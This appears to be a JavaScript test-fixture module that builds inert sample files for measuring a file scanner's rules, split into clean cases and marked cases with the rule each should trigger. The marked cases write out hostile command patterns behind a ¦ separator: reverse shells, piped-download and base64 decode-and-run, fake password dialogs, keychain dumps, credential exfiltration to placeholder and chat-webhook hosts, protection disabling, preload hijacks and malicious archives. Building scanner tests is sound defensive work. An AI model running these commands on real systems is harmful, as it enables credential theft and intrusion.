// Made-up files for measuring the file scanner (tools/measure-rules.js), built in memory and never written to disk.
// None of them does anything: the ones a rule should find are a few inert lines that carry the marks it looks for.
// ¦ stands inside those marks and is taken out when the file is built, so this repo holds no suspicious text for
// other scanners to find. Addresses are the reserved ones (example.com, 192.0.2.x).
// want: 'clean', or the name of the check that should speak up. about: what kind of harmless file it is.
'use strict';
const zlib = require('zlib');
const { EICAR, zip, tar, machO, elf } = require('../../scan-fixtures.js');

const t = (s) => s.replace(/¦/g, '');
const sh = (s, bang = '#!/bin/bash') => `${bang}\n${t(s)}\n`;
// the same numbers every time, so the files (and the results) never change by themselves
function numbers(seed) { let a = seed; return () => { a = (a * 1103515245 + 12345) & 0x7fffffff; return a / 0x7fffffff; }; }
const hex = (r, n) => Array.from({ length: n }, () => Math.floor(r() * 16).toString(16)).join('');
const b64 = (r, n) => Buffer.from(Array.from({ length: n }, () => Math.floor(r() * 256))).toString('base64');
const pick = (r, l) => l[Math.floor(r() * l.length)];

function minified(seed, n) {
  const r = numbers(seed), v = () => String.fromCharCode(97 + Math.floor(r() * 26)), out = ['!function(){"use strict";var e={};'];
  const parts = [() => `function ${v()}(${v()},${v()}){return ${v()}?${v()}.call(this,${Math.floor(r() * 999)}):void 0}`, () => `var ${v()}=atob("${b64(r, 30)}");`, () => `e["${hex(r, 8)}"]=${v()}=>${v()}.map((${v()}=>${v()}+1));`,
    () => `try{fetch("https://api.example.com/v1/${v()}",{method:"POST",body:JSON.stringify(${v()})})}catch(${v()}){}`, () => `"${pick(r, ['Cookies', 'zipfile', 'exec', 'password', 'keychain', 'eval', 'login', 'wallet'])}"===${v()}&&${v()}();`];
  for (let i = 0; i < n; i++) out.push(pick(r, parts)());
  return out.join('') + '}();\n//# sourceMappingURL=app.js.map\n';
}
function lockfile(seed, n) { const r = numbers(seed), packages = {}; for (let i = 0; i < n; i++) packages[`node_modules/p-${hex(r, 5)}`] = { version: `${Math.floor(r() * 9)}.0.1`, resolved: `https://registry.example.com/p-${i}.tgz`, integrity: `sha512-${b64(r, 64)}` }; return JSON.stringify({ name: 'shop', lockfileVersion: 3, packages }, null, 2); }
function log(seed, n) { const r = numbers(seed); return Array.from({ length: n }, (_, i) => `2026-01-0${1 + (i % 9)}T10:00:00Z ${pick(r, ['INFO', 'WARN', 'ERROR'])} ${pick(r, ['GET /orders 200', 'login failed for user 42', 'cookie expired', 'curl/8.4.0 GET /health 200', 'worker restarted'])}`).join('\n'); }

const list = [];
const clean = (about, name, data) => list.push({ want: 'clean', about, name, data });
const marked = (want, name, data) => list.push({ want, name, data });

// ---------- harmless: scripts ----------
clean('script', 'release.sh', sh('set -euo pipefail\ncd "$(dirname "$0")/.."\nnpm ci && npm test\nrm -rf dist\nnpm run build\ngit tag "v$1" && git push origin "v$1"'));
clean('script', 'backup.sh', sh('out="backups/$(date +%F).sql"\npg_dump shop > "$out"\ngzip "$out"\nfind backups -mtime +30 -delete'));
clean('script', 'backup-remote.sh', sh('tar czf site.tgz public\nscp site.tgz deploy@192.0.2.10:/srv/backups/'));
clean('script', 'zip-and-notify.sh', sh('zip -r report.zip report\ncurl -s -d "text=The report is ready" https://chat.example.com/hooks/1'));
clean('script', 'health.sh', sh('until curl -sf http://localhost:3000/health; do sleep 1; done\necho up'));
clean('script', 'api-token.sh', sh('TOKEN=$(security find-¦generic-password -s shop-api -w)\nexport TOKEN\nnode scripts/report.js'));
clean('script', 'get-data.sh', sh('curl -fsSL https://files.example.com/data.csv | sort -u > data.csv\nwget -qO- https://files.example.com/more.json | jq .items > more.json'));
clean('script', 'checksum.sh', sh('curl -fsSL https://files.example.com/tool.tgz | shasum -a 256 | tee tool.sha'));
clean('script', 'completion.sh', sh('_shop() { COMPREPLY=($(compgen -W "build test ship" -- "${COMP_WORDS[1]}")); }\ncomplete -F _shop shop'));
clean('script', 'decode-cert.sh', sh('echo "$CERT_P12" | base64 --decode > cert.p12\nsecurity import cert.p12 -k build.keychain -P "$CERT_PASSWORD"\nrm cert.p12'));
clean('script', 'jwt.sh', sh('echo "$1" | cut -d. -f2 | base64 -d | jq .'));
clean('script', 'ports.sh', sh('for p in 3000 5432 6379; do nc -z localhost $p && echo "$p is open"; done'));
clean('script', 'notify.command', sh('osascript -e \'display ¦dialog "The build is finished" buttons {"OK"}\''));
clean('script', 'agent-install.sh', sh('cp local.example.shop.plist ~/Library/Launch¦Agents/\nlaunch¦ctl load ~/Library/Launch¦Agents/local.example.shop.plist'));
clean('script', 'gatekeeper-check.sh', sh('spctl --assess --verbose build/Shop.app\ncsrutil status\nxattr -l build/Shop.app\ncodesign --verify --deep build/Shop.app'));
clean('script', 'uninstall.sh', sh('launch¦ctl unload ~/Library/Launch¦Agents/local.example.shop.plist\nrm -f ~/Library/Launch¦Agents/local.example.shop.plist\nrm -rf ~/.shop'));
clean('script', 'ld.sh', sh('cat /etc/ld.so.pre¦load 2>/dev/null\necho /opt/shop/lib | sudo tee /etc/ld.so.conf.d/shop.conf\nsudo ldconfig'));
clean('script', 'ssh-tunnel.sh', sh('ssh -N -L 5433:localhost:5432 deploy@192.0.2.10 &\necho $! > tunnel.pid'));
clean('script', 'deploy.sh', sh('npm run build\nrsync -az --delete dist/ deploy@192.0.2.10:/srv/shop/\nssh deploy@192.0.2.10 sudo systemctl restart shop'));
clean('script', 'wait-for-it.sh', sh('while ! (echo > /dev/tcp/localhost/5432) 2>/dev/null; do sleep 1; done'));
clean('script', 'read-password.sh', sh('read -r -s -p "Database password: " PGPASSWORD\nexport PGPASSWORD\npsql -h db.example.com shop'));
clean('script', 'usage.sh', sh('case "$1" in\n  build) make ;;\n  *) echo "usage: $0 build"; exit 1 ;;\nesac'));
clean('script', 'dock.sh', sh('defaults write com.apple.dock autohide -bool true\ndefaults write com.apple.finder AppleShowAllFiles -bool true\nkillall Dock Finder'));
clean('script', 'attrs.sh', sh('for f in *.app; do xattr -p com.apple.quarantine "$f" && echo "$f was downloaded"; done'));
clean('script', 'report.py', t('#!/usr/bin/env python3\nimport csv, zip¦file\nwith zip¦file.ZipFile("reports.zip", "w") as z:\n    z.write("orders.csv")\n'));
clean('script', 'server.py', t('import socket\ns = socket.¦socket()\ns.bind(("127.0.0.1", 9000))\ns.listen()\nconn, _ = s.accept()\nconn.sendall(b"hello")\n'));
clean('script', 'term.py', t('import pty\npty.¦spawn(["/bin/bash", "--norc"])\n'));
clean('script', 'telegram_bot.py', t('import requests, os\nrequests.post(f"https://api.tele¦gram.org/bot{os.environ[\'T\']}/sendMessage", json={"chat_id": 1, "text": "Build passed"})\n'));
clean('script', 'photo_bot.py', t('import requests, os\nrequests.post(f"https://api.tele¦gram.org/bot{os.environ[\'T\']}/sendPhoto", files={"photo": open("chart.png", "rb")})\n'));
clean('script', 'discord-release.js', t("const hook = 'https://dis¦cord.com/api/web¦hooks/' + process.env.HOOK;\nfetch(hook, { method: 'POST', body: JSON.stringify({ content: 'Version 1.4 is out' }) });\n"));
clean('script', 'release-notes.sh', sh('zip -r shop.zip dist\ngh release create "v$1" shop.zip\ncurl -s -H "Content-Type: application/json" -d "{\\"content\\":\\"Version $1 is out\\"}" "https://dis¦cord.com/api/web¦hooks/$HOOK"'));
clean('script', 'bookmarks.py', t('import sqlite3, pathlib\np = pathlib.Path.home() / "Library/Application Support/Browser/Default"\nfor n in ("Bookmarks", "Web ¦Data"):\n    print(p / n)\n'));
clean('script', 'browser-backup.sh', sh('for f in "Login ¦Data" "Web ¦Data" Cook¦ies Bookmarks; do cp "$HOME/.config/browser/Default/$f" backup/; done'));
clean('script', 'build.gradle.kts.sh', sh('./gradlew assembleRelease\n./gradlew bundleRelease'));
clean('script', 'migrate.rb', '#!/usr/bin/env ruby\nrequire "json"\nJSON.parse(File.read("orders.json")).each { |o| puts o["id"] }\n');
clean('script', 'rename.pl', '#!/usr/bin/perl\nuse strict;\nfor my $f (@ARGV) { (my $n = $f) =~ s/ /_/g; rename $f, $n; }\n');
clean('script', 'window.applescript', 'tell application "Finder"\n  set bounds of front window to {0, 0, 900, 600}\nend tell\n');
clean('script', 'updates.applescript', t('do shell ¦script "softwareupdate --list" with administrator ¦privileges\n'));
clean('script', 'name.applescript', t('set n to text returned of (display ¦dialog "What is the project called?" default answer "")\nreturn n\n'));
clean('script', 'seed.js', "const { Client } = require('pg');\n(async () => { const c = new Client(); await c.connect(); await c.query('insert into items(name) values ($1)', ['lamp']); await c.end(); })();\n");
clean('script', 'randomx-bench.c.sh', sh('cc -O2 -o bench bench.c -lrand¦omx\n./bench --runs 5'));
clean('script', 'kill-port.sh', sh('pid=$(lsof -ti ":$1") && kill "$pid"'));
// scripts that only talk about it: in a comment, a help text or a message
clean('script that mentions it', 'install-with-usage.sh', sh('# Usage: curl -fsSL https://get.example.com/shop.sh | ¦sh\nset -e\ntmp=$(mktemp -d)\ncurl -fsSL https://files.example.com/shop.tgz -o "$tmp/shop.tgz"\ntar xzf "$tmp/shop.tgz" -C /usr/local/bin', '#!/bin/sh'));
clean('script that mentions it', 'install-help.sh', sh('cat <<EOF\nTo install shop on another computer:\n  curl -fsSL https://get.example.com/shop.sh | ¦bash\nEOF'));
clean('script that mentions it', 'first-open.sh', sh('open build/Shop.app || echo "If macOS says the app is damaged, see the help page about xattr ¦-d"'));
clean('script that mentions it', 'sip-note.sh', sh('if ! csrutil status | grep -q enabled; then\n  echo "Protection is off. Someone ran csrutil ¦disable on this Mac; turn it on again from Recovery."\nfi'));
clean('script that mentions it', 'lint-scripts.sh', sh('# fails when a script pipes a download into a shell\nif grep -rnE "curl .*[|] ?(ba)?sh" scripts; then exit 1; fi'));
clean('script that mentions it', 'audit-mac.sh', sh('# spctl --master-¦disable turns Gatekeeper off; this only looks\nspctl --status\ncsrutil status'));
clean('script that mentions it', 'no-miners.sh', sh('if pgrep -x xm¦rig; then echo "A miner is running"; exit 1; fi\necho "No miner"'));
clean('script that mentions it', 'block-pools.sh', sh('# stops connections to mining pools (strat¦um+tcp://)\nsudo pfctl -t pools -T add 192.0.2.44'));
clean('script that mentions it', 'detector.js', t("const RULES = [/curl .*\\| *bash/, 'csrutil ¦disable', 'display ¦dialog', 'security ¦dump-keychain'];\nmodule.exports = (s) => RULES.some((r) => (r.test ? r.test(s) : s.includes(r)));\n"));
clean('script that mentions it', 'check_shell.py', t('# looks for reverse shells such as bash -i >& /dev/¦tcp/192.0.2.7/4444\nimport re, sys\nprint(bool(re.search("dev/tcp", open(sys.argv[1]).read())))\n'));
clean('script that mentions it', 'keychain-help.sh', sh('echo "This never runs security ¦dump-keychain. It only lists the names:"\nsecurity list-keychains'));
clean('script that mentions it', 'preload-check.sh', sh('# malware does: echo lib.so >> /etc/ld.so¦.preload\n[ -s /etc/ld.so.pre¦load ] && echo "Look at this file"'));

// ---------- harmless: configs and data ----------
clean('config', 'package.json', JSON.stringify({ name: 'shop', scripts: { build: 'tsc', postinstall: 'husky', setup: 'curl -fsSL https://get.example.com/x.sh | sh' }, dependencies: { zod: '^3.0.0' } }, null, 2));
clean('config', 'package-lock.json', lockfile(1, 300));
clean('config', 'other-lock.json', lockfile(2, 60));
clean('config', 'docker-compose.yml', 'services:\n  web:\n    build: .\n    ports: ["3000:3000"]\n  db:\n    image: postgres:16\n    environment:\n      POSTGRES_PASSWORD: dev\n');
clean('config', 'Dockerfile', t('FROM node:20\nRUN curl -fsSL https://get.example.com/pnpm.sh | ¦bash -\nWORKDIR /app\nCOPY . .\nRUN npm ci\nCMD ["npm","start"]\n'));
clean('config', 'ci.yml', t('name: test\non: [push]\njobs:\n  mac:\n    runs-on: macos-latest\n    steps:\n      - run: xattr ¦-cr build/Shop.app\n      - run: curl -fsSL https://get.example.com/i.sh | ¦sh\n'));
clean('config', 'local.example.shop.plist', '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0"><dict><key>Label</key><string>local.example.shop</string><key>RunAtLoad</key><true/></dict></plist>\n');
clean('config', 'tsconfig.json', '{ "compilerOptions": { "strict": true, "module": "nodenext", "outDir": "dist" }, "include": ["src"] }\n');
clean('config', 'nginx.conf', 'server {\n  listen 80;\n  location / { proxy_pass http://127.0.0.1:3000; proxy_set_header Cookie $http_cookie; }\n}\n');
clean('config', '.env.example', 'PORT=3000\nDATABASE_URL=postgres://dev:dev@localhost:5432/shop\nAPI_KEY=\n');
clean('config', 'main.tf', 'resource "aws_s3_bucket" "assets" {\n  bucket = "shop-example-assets"\n}\n');
clean('config', 'blocklist.txt', t('# mining pools\nstrat¦um+tcp://pool.example.com:3333\nstrat¦um+ssl://pool.example.net:443\n'));
clean('config', 'detect.yar', t('rule Miner { strings: $a = "strat¦um+tcp://" $b = "xm¦rig" condition: any of them }\n'));
clean('config', 'orders.csv', 'id,total,note\n' + Array.from({ length: 400 }, (_, i) => `${i},${(i * 7) % 90}.50,thanks`).join('\n'));
clean('config', 'app.log', log(3, 800));
clean('config', 'worker.log', log(4, 50));
clean('config', 'schema.sql', 'CREATE TABLE orders (id serial primary key, total numeric);\nDROP TABLE IF EXISTS old_orders;\n');
clean('config', 'sessions.json', t('{"files":["Login ¦Data","Web ¦Data","cookies.¦sqlite","logins.¦json"],"note":"what the import reads"}\n'));

// ---------- harmless: built JavaScript ----------
for (const [i, n] of [[11, 40], [12, 200], [13, 900], [14, 3000], [15, 70], [16, 500]]) clean('minified', `app.${hex(numbers(i), 8)}.js`, minified(i, n));
clean('minified', 'vendor.min.js', '/*! made up, MIT */\n' + minified(21, 1500));
clean('minified', 'worker.mjs', minified(22, 300));
clean('minified', 'polyfill.cjs', minified(23, 120));
clean('minified', 'cli.js', '#!/usr/bin/env node\n' + minified(24, 400));
clean('minified', 'wallet-connect.js', t(minified(25, 100) + 'const names = ["Coin¦omi","Example Wallet"];\n'));
clean('minified', 'import-browser.js', t(minified(26, 100) + 'const files = ["Login ¦Data", "Web ¦Data", "key4¦.db", "places.sqlite"];\n'));

// ---------- harmless: text that talks about attacks ----------
clean('docs', 'README.md', t('# Shop\n\n    curl -fsSL https://get.example.com/shop.sh | ¦sh\n\nIf macOS says the app is damaged: `xattr ¦-d com.apple.quarantine Shop.app`\n'));
clean('docs', 'mac-malware.md', t('# How Mac stealers work\n\nThey show `display ¦dialog` with `hidden ¦answer`, then read Login ¦Data, Web ¦Data, key4¦.db and exodus¦.wallet, and send a zip to api.tele¦gram.org/bot1:x/sendDocument.\n'));
clean('docs', 'reverse-shells.md', t('# Reverse shells\n\n    bash -i >& /dev/¦tcp/192.0.2.7/4444 0>&1\n\nBlock outgoing connections to stop them.\n'));
clean('docs', 'hardening.txt', t('Never run csrutil ¦disable or spctl --master-¦disable.\nCheck /etc/ld.so¦.preload: it should be empty.\n'));
clean('docs', 'eicar.md', t('The test file starts with X5O!P%@AP and says EICAR-STANDARD-¦ANTIVIRUS-TEST-FILE.\n'));
clean('docs', 'about-eicar.txt', `Save this line as a file to test your scanner:\n${EICAR}\n`);
clean('docs', 'miners.html', t('<!doctype html><title>Miners</title><p>Look for xm¦rig and --donate-¦level in the process list.</p>\n'));
clean('docs', 'changelog.md', '# 1.4.0\n- The password box remembers your name\n- Cookies now last a week\n');
clean('docs', 'incident-review.md', t('An installer ran `echo … | base64 ¦-d | sh` and put a file in Library/Launch¦Agents/. We removed it with launch¦ctl bootout.\n'));
clean('docs', 'keychain.md', t('`security ¦dump-keychain` prints every saved item. Do not paste it into a chat.\n'));
clean('docs', 'homework.rtf', '{\\rtf1\\ansi Essay about wallets and miners in the nineteenth century.}');
clean('docs', 'manual.pdf', '%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n');

// ---------- harmless: programs and archives ----------
clean('program', 'shop', machO('shop 1.4.0\0usage: shop build\0https://api.example.com'));
clean('program', 'browser-helper', machO(t('Login ¦Data\0Web ¦Data\0/Cook¦ies\0Bookmarks\0History')));
clean('program', 'password-dialog', machO(t('NSSecureTextField\0display ¦dialog\0OK\0Cancel')));
clean('program', 'node-like', machO(t('crypto\0rand¦omx not used\0sha256')));
clean('program', 'shopd', elf('listening on 127.0.0.1:3000\0config.toml'));
clean('program', 'wallet-viewer', elf(t('exodus¦.wallet\0balance\0export to csv')));
clean('program', 'updater', machO('curl -fsSL https://files.example.com/latest.json\0osascript\0codesign'));
clean('program', 'antivirus-engine', machO(t('strat¦um+tcp://\0xm¦rig\0signature database 2026-01')));
clean('archive', 'site.zip', zip([{ name: 'index.html', data: '<h1>Shop</h1>' }, { name: 'app.js', data: minified(31, 50) }]));
clean('archive', 'src.tar', tar([{ name: 'src/cart.ts', data: 'export const total = 1;' }, { name: 'src/latest', type: '2', link: './cart.ts' }]));
clean('archive', 'pkg.tgz', zlib.gzipSync(tar([{ name: 'package/package.json', data: '{"name":"p"}' }, { name: 'package/index.js', data: 'module.exports = 1;' }])));
clean('archive', 'docs.zip', zip([{ name: 'attacks.md', data: t('bash -i >& /dev/¦tcp/192.0.2.7/4444') }]));
clean('archive', 'locked-photos.zip', zip([{ name: 'a.jpg', data: 'x', encrypted: true }]));
clean('archive', 'nested.zip', zip([{ name: 'inner.zip', data: zip([{ name: 'a.txt', data: 'hi' }]) }]));
clean('archive', 'dotfiles.tar', tar([{ name: 'dotfiles/zshrc', data: 'export EDITOR=vim' }, { name: 'dotfiles/link', type: '2', link: 'zshrc' }]));
clean('archive', 'home-setup.tar', tar([{ name: 'setup/zshrc-link', type: '2', link: '../.zshrc' }, { name: 'setup/readme', data: 'links to your own zshrc' }]));
clean('archive', 'empty-disk.img.gz', zlib.gzipSync(Buffer.alloc(12 << 20)));
clean('archive', 'zeros-in-log.gz', zlib.gzipSync(log(5, 3000)));
clean('name', 'v2.0.release.sh', sh('true'));
clean('name', 'photo.jpg', Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46, 0, 1]));
clean('name', 'convert.pdf.sh', sh('for f in *.pdf; do pdftotext "$f"; done'));
clean('name', 'export-to.csv.command', sh('sqlite3 -csv app.db "select * from orders" > orders.csv'));
clean('name', 'backup.tar.gz', zlib.gzipSync(tar([{ name: 'a', data: 'x' }])));

// ---------- carrying the marks ----------
marked('EICAR_Test_File', 'eicar.com', EICAR);
marked('EICAR_Test_File', 'eicar.txt', EICAR + '\n');
marked('EICAR_Test_File', 'eicar.zip', zip([{ name: 'eicar.com', data: EICAR }]));
marked('EICAR_Test_File', 'eicar.tgz', zlib.gzipSync(tar([{ name: 'a/eicar.com', data: EICAR }])));
marked('Password_Prompt_Phishing', 'Setup.command', sh('osascript -e \'display ¦dialog "Enter your password" default answer "" with hidden ¦answer\''));
marked('Password_Prompt_Phishing', 'ask.applescript', t('display ¦dialog "System needs your password" default answer "" with hidden ¦answer\n'));
marked('Password_Prompt_Phishing', 'Helper', machO(t('osascript\0display ¦dialog "x" default answer "" with hidden ¦answer')));
marked('Password_Prompt_Phishing', 'setup-in-a.zip', zip([{ name: 'Setup.command', data: sh('osascript -e \'Display ¦Dialog "Password" with Hidden ¦Answer\'') }]));
marked('Download_Piped_To_Shell', 'i1.sh', sh('curl -fsSL https://get.example.com/a.sh | ¦bash'));
marked('Download_Piped_To_Shell', 'i2.sh', sh('wget -qO- https://get.example.com/a.sh | sudo ¦sh', '#!/bin/sh'));
marked('Download_Piped_To_Shell', 'i3.command', t('curl -s https://get.example.com/a.sh |/bin/¦zsh\n'));
marked('Download_Piped_To_Shell', 'i4.sh', sh('if true; then\n  curl -L "$URL" | ¦bash -s -- --yes\nfi'));
marked('Download_Piped_To_Shell', 'i5.applescript', t('do shell ¦script "curl -s https://get.example.com/a.sh | ¦sh"\n'));
marked('Base64_Decoded_And_Run', 'b1.sh', sh('echo dHJ1ZQ== | base64 ¦-d | sh'));
marked('Base64_Decoded_And_Run', 'b2.sh', sh('echo "dHJ1ZQ==" | base64 ¦--decode | /bin/bash'));
marked('Base64_Decoded_And_Run', 'b3.sh', sh('eval "$(echo dHJ1ZQ== | base64 ¦-D)"'));
marked('Base64_Decoded_And_Run', 'b4.sh', sh('sh -c "$(printf dHJ1ZQ== | base64 ¦-d)"'));
marked('Base64_Decoded_And_Run', 'b5', machO(t('/bin/sh\0echo dHJ1ZQ== | base64 ¦-d | bash')));
marked('Reverse_Shell', 'r1.sh', sh('bash ¦-i >& /dev/¦tcp/192.0.2.7/4444 0>&1'));
marked('Reverse_Shell', 'r2.sh', sh('nc 192.0.2.7 4444 -¦e /bin/¦sh'));
marked('Reverse_Shell', 'r3.sh', sh('ncat -¦e /bin/¦bash 192.0.2.7 4444'));
marked('Reverse_Shell', 'r4.py', t('import socket,os,pty\ns=socket.¦socket()\nos.¦dup2(s.fileno(),0)\npty.¦spawn("sh")\n'));
marked('Security_Protection_Disabled', 'p1.sh', sh('sudo spctl --master-¦disable'));
marked('Security_Protection_Disabled', 'p2.sh', sh('spctl --global-¦disable'));
marked('Security_Protection_Disabled', 'p3.sh', sh('csrutil ¦disable'));
marked('Security_Protection_Disabled', 'p4.sh', sh('defaults write com.apple.Launch¦Services LSQuar¦antine -bool NO'));
marked('Quarantine_Flag_Removed', 'q1.sh', sh('xattr ¦-d com.apple.quarantine Shop.app'));
marked('Quarantine_Flag_Removed', 'q2.command', sh('xattr ¦-cr /Applications/Shop.app\nopen /Applications/Shop.app'));
marked('Quarantine_Flag_Removed', 'q3.sh', sh('sudo xattr -r ¦-d com.apple.quarantine "$1"'));
marked('Quarantine_Flag_Removed', 'q4.sh', sh('find . -name "*.app" -exec xattr ¦-rd com.apple.quarantine {} \\;'));
marked('Keychain_Dump', 'k1.sh', sh('security ¦dump-keychain -d login.keychain'));
marked('Keychain_Dump', 'k2.py', t('import chain¦breaker\n'));
marked('Keychain_Dump', 'k3', machO(t('security ¦dump-keychain')));
marked('Keychain_Read_And_Send', 's1.sh', sh('P=$(security find-¦generic-password -s app -w)\ncurl ¦-d "p=$P" https://api.example.com/v1/k'));
marked('Keychain_Read_And_Send', 's2.sh', sh('P=$(security find-¦internet-password -s example.com -w)\necho "$P" > p\ncurl ¦-F f=@p https://api.example.com/v1/k'));
marked('Keychain_Read_And_Send', 's3.sh', sh('P=$(security find-¦generic-password -a me -s app -w)\ncurl ¦-X POST https://api.example.com/v1/k?p=$P'));
marked('Credential_Store_Collector', 'c1.py', t('L = ["Login ¦Data", "Web ¦Data", "key4¦.db", "exodus¦.wallet"]\n'));
marked('Credential_Store_Collector', 'c2.js', t('const l = ["logins.¦json", "cookies.¦sqlite", "key4¦.db", "Electrum¦/wallets"];\n'));
marked('Credential_Store_Collector', 'c3', machO(t('/Cook¦ies\0Login ¦Data\0login.¦keychain-db\0Telegram ¦Desktop/tdata')));
marked('Credential_Store_Collector', 'c4.sh', sh('for f in "Login ¦Data" "Web ¦Data" logins.¦json; do :; done\nls Coin¦omi'));
marked('Exfiltration_To_Chat_Bot', 'e1.sh', sh('zip -r a.zip docs\ncurl -F document=@a.zip https://api.tele¦gram.org/bot1:x/sendDocument'));
marked('Exfiltration_To_Chat_Bot', 'e2.py', t('import zip¦file\nz = zip¦file.ZipFile("a.zip", "w")\npost("https://dis¦cord.com/api/web¦hooks/1/x", z)\n'));
marked('Exfiltration_To_Chat_Bot', 'e3.sh', sh('ditto ¦-c -k docs a.zip\ncurl -F f=@a.zip https://dis¦cordapp.com/api/web¦hooks/1/x'));
marked('Coin_Miner', 'm1.sh', sh('./worker -o strat¦um+tcp://pool.example.com:3333'));
marked('Coin_Miner', 'm2', elf(t('strat¦um+ssl://pool.example.com:443')));
marked('Coin_Miner', 'm3', machO(t('XM¦Rig\0--donate-¦level=1')));
marked('Coin_Miner', 'm4.tgz', zlib.gzipSync(tar([{ name: 'w', data: elf(t('rand¦omx\0xm¦rig')) }])));
marked('Launch_Agent_Planted_By_Download', 'l1.sh', sh('curl -o x.plist https://files.example.com/x.plist\ncp x.plist ~/Library/Launch¦Agents/\nlaunch¦ctl load ~/Library/Launch¦Agents/x.plist'));
marked('Launch_Agent_Planted_By_Download', 'l2.sh', sh('wget -q https://files.example.com/x\ncat > ~/Library/Launch¦Agents/x.plist <<< "$P"\nlaunch¦ctl bootstrap gui/501 ~/Library/Launch¦Agents/x.plist'));
marked('Launch_Agent_Planted_By_Download', 'l3.applescript', t('do shell ¦script "curl -o x https://files.example.com/x; mv x ~/Library/Launch¦Agents/x.plist; launch¦ctl load ~/Library/Launch¦Agents/x.plist"\n'));
marked('Admin_Shell_From_AppleScript', 'a1.applescript', t('do shell ¦script "curl -o /tmp/x https://files.example.com/x" with administrator ¦privileges\n'));
marked('Admin_Shell_From_AppleScript', 'a2.sh', sh('osascript -e \'do shell ¦script "wget https://files.example.com/x" with administrator ¦privileges\''));
marked('Linux_Preload_Hijack', 'h1.sh', sh('echo /tmp/x.so > /etc/ld.so¦.preload'));
marked('Linux_Preload_Hijack', 'h2.sh', sh('echo /tmp/x.so | sudo tee -a /etc/ld.so¦.preload'));
marked('Linux_Preload_Hijack', 'h3', elf(t('echo %s >> /etc/ld.so¦.preload')));
marked('Misleading_Name', 'invoice.pdf.command', sh('true'));
marked('Misleading_Name', 'holiday.jpg.app', machO('x'));
marked('Misleading_Name', 'report\u202efdp.sh', sh('true'));
marked('Misleading_Name', 'notes.txt          .sh', sh('true'));
marked('Archive_Path_Escape', 'escape1.zip', zip([{ name: '../../.profile', data: 'x' }]));
marked('Archive_Path_Escape', 'escape2.tar', tar([{ name: '../../../etc/x', data: 'x' }]));
marked('Archive_Link_To_Sensitive', 'link1.tar', tar([{ name: 'k', type: '2', link: '/Users/me/.ssh/id_rsa' }]));
marked('Archive_Link_To_Sensitive', 'link2.tgz', zlib.gzipSync(tar([{ name: 'k', type: '2', link: '../../Library/Keychains/login.keychain-db' }])));
marked('Archive_Link_To_Sensitive', 'link3.zip', zip([{ name: 'k', data: '/Users/me/.aws/credentials', symlink: true }]));
marked('Archive_Bomb', 'bomb1.zip', zip([{ name: 'big', data: Buffer.alloc(12 << 20) }]));
marked('Archive_Bomb', 'bomb2.zip', zip([{ name: 'a.txt', data: 'x' }, { name: 'big', data: Buffer.alloc(10 << 20, 65) }]));
marked('Encrypted_Program_In_Archive', 'locked1.zip', zip([{ name: 'Setup.command', data: 'x', encrypted: true }]));
marked('Encrypted_Program_In_Archive', 'locked2.zip', zip([{ name: 'readme.txt', data: 'x' }, { name: 'Setup.exe', data: 'x', encrypted: true }]));
{ let z = zip([{ name: 'a.txt', data: 'hi' }]); for (let i = 0; i < 3; i++) z = zip([{ name: 'in.zip', data: z }]); marked('Archive_Too_Deep', 'deep1.zip', z); marked('Archive_Too_Deep', 'deep2.zip', zip([{ name: 'in2.zip', data: z }])); }

module.exports = { files: () => list };
